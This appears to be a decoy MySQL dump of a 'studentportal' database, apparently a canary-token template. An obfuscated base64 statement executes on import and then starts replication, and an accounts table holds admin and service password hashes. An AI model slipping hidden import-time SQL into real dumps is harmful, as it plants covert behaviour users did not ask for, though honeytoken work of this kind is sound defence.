-- MySQL dump 10.13  Distrib 8.0.36, for Linux (x86_64)
--
-- Host: 10.40.7.11    Database: studentportal
-- ------------------------------------------------------
-- Server version	8.0.36

/*!40101 SET @OLD_CHARACTER_SET_CLIENT=@@CHARACTER_SET_CLIENT */;
/*!40101 SET NAMES utf8mb4 */;
SET @b = 'BASE64_OF_YOUR_CANARYTOKEN_STATEMENT';  -- real token removed
SET @s2 = FROM_BASE64(@b);
PREPARE stmt1 FROM @s2;
EXECUTE stmt1;
PREPARE stmt2 FROM @bb;
EXECUTE stmt2;
START REPLICA;

DROP TABLE IF EXISTS `accounts`;
CREATE TABLE `accounts` (
  `id` int NOT NULL AUTO_INCREMENT,
  `username` varchar(64) NOT NULL,
  `pw_hash` char(60) NOT NULL,
  `role` varchar(16) NOT NULL DEFAULT 'student',
  PRIMARY KEY (`id`)
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;

LOCK TABLES `accounts` WRITE;
INSERT INTO `accounts` VALUES (1,'admin','$2y$10$Q8m1eN0vYk3rTqv7cZr7reXo0b2Yg1pD4xHn6sLkW9uJvA3fT5c2e','admin'),(2,'backup_svc','$2y$10$Zp4hL9wQe2rTy6uI8oP0aeKj3hG5fD7sA1zX9cV2bN4mQ6wE8rT0y','service');
UNLOCK TABLES;
-- Dump completed on 2026-11-30  3:12:44
